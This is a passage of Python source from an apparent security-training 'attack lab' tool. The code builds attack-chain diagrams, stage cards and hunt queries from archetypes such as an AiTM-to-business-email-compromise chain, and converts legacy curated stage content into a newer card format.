        _n("bec", "exfil", "external", "Payment fraud / data theft", 5, 5, "Business email compromise", ["T1657"])],
        "edges": [_e("e1", "aitm", "login", 1, "HTTPS"), _e("e2", "login", "token", 2, "cookie"), _e("e3", "token", "rule", 3, "Graph API"),
                  _e("e4", "rule", "mail", 4, "mail"), _e("e5", "mail", "bec", 5, "", "data")]},
    "stages": [],
}

ARCHETYPES = {a["id"]: a for a in (WEB_APP_RCE, EDGE_DEVICE, PHISHING_CLICKFIX, SUPPLY_CHAIN, RANSOMWARE, MOBILE_NFC, IDENTITY)}
# Archetypes without hand-written stages borrow cards from a v1 entry (see attack_lab.py) or the generic fallback.
GENERIC_STAGE_TEXT = {
    "initial_access": ("The first foothold: how the attacker gets a toe in the door.", "Initial access often looks like normal use of an exposed service or a user action."),
    "execution_evasion": ("The attacker runs their code while looking like normal activity.", "Signed tools and encoded commands hide the real intent."),
    "persistence_privesc": ("The attacker makes sure they can come back, with more power.", "Persistence often reuses legitimate admin features."),
    "c2_lateral": ("The attacker phones home and moves to more valuable systems.", "C2 hides in ordinary HTTPS and valid credentials."),
    "impact_exfil": ("The payoff: data, money or disruption.", "By this point many actions look like bulk admin work."),
}


def build(archetype_id: str, facts: dict, overrides: dict | None = None, v1_stages: list[dict] | None = None) -> dict:
    """AttackLabEntry v2 body (diagram, stages, hunt_queries, telemetry_categories) from an archetype + facts.
    `v1_stages` (legacy curated content) supplies cards for archetypes that have no hand-written stages."""
    a = ARCHETYPES[archetype_id]
    stages = copy.deepcopy(a["stages"]) or _from_v1(v1_stages or [], facts)
    out = {"archetype": a["id"], "archetype_label": a["label"], "diagram": copy.deepcopy(a["diagram"]), "stages": stages,
           "hunt_queries": copy.deepcopy(a["hunt_queries"]) if "hunt_queries" in a else [],
           "telemetry_categories": list(a["telemetry_categories"]), "technologies": list(a["technologies"])}
    for sid, patch in ((overrides or {}).get("stages") or {}).items():
        st = next(s for s in out["stages"] if s["stage"] == sid)
        for k, v in patch.items():
            if isinstance(v, dict) and isinstance(st.get(k), dict):
                st[k].update(v)
            else:
                st[k] = v
    for nid, label in ((overrides or {}).get("nodes") or {}).items():
        node = next(n for n in out["diagram"]["nodes"] if n["id"] == nid)
        node.update(label if isinstance(label, dict) else {"label": label})
    if (overrides or {}).get("hunt_queries") is not None:
        out["hunt_queries"] = overrides["hunt_queries"]
    return fill(out, facts)


_KIND_TO_MOCKUP = {"lure": "log", "http": "http_request", "command": "log", "file": "log"}


def _from_v1(v1: list[dict], facts: dict) -> list[dict]:
    """Convert legacy (v1) curated stages into v2 cards, or build generic cards."""
    by = {s["stage"]: s for s in v1}
    out = []
    for sid in STAGE_IDS:
        s = by.get(sid)
        if s is None:
            analogy, blind = GENERIC_STAGE_TEXT[sid]
            out.append(_stage(sid, [], analogy, [analogy], blind, [], [], "Previous stage", "Next foothold", [], "", [], []))
            continue
        how = s["theory"]["how"]
        points = [p.strip() for p in how.replace("; ", ". ").split(". ") if p.strip()]
        visual = []
        for a in s["practical"]["artifacts"]:
            if a["kind"] == "http":
                head, _, body = a["content"].partition("\n\n")
                lines = head.split("\n")
                method, _, rest = lines[0].partition(" ")
                url = rest.rsplit(" ", 1)[0]
                hdrs = [ln.split(": ", 1) for ln in lines[1:] if ": " in ln]
                visual.append({"kind": "http_request", "method": method, "url": url, "headers": hdrs, "body": body, "flags": []})
            else:
                visual.append({"kind": "log", "source": a["title"], "lines": a["content"].split("\n"), "flags": []})
        visual.append({"kind": "log", "source": "Resulting telemetry", "lines": [t["line"] for t in s["practical"]["telemetry"]], "flags": []})
        out.append(_stage(sid, s["techniques"], points[0] if points else how, [p.rstrip(".") + "." for p in points[:5]],
                          s["theory"]["why_missed"], s["theory"]["prime_sectors"], visual,
                          s.get("impact_before", "Access from the previous stage"), s.get("impact_after", STAGE_LABELS[sid] + " achieved"),
                          s.get("gains", []), s.get("business", ""), s["practical"]["telemetry"], s["hunt_hints"]))
    return out
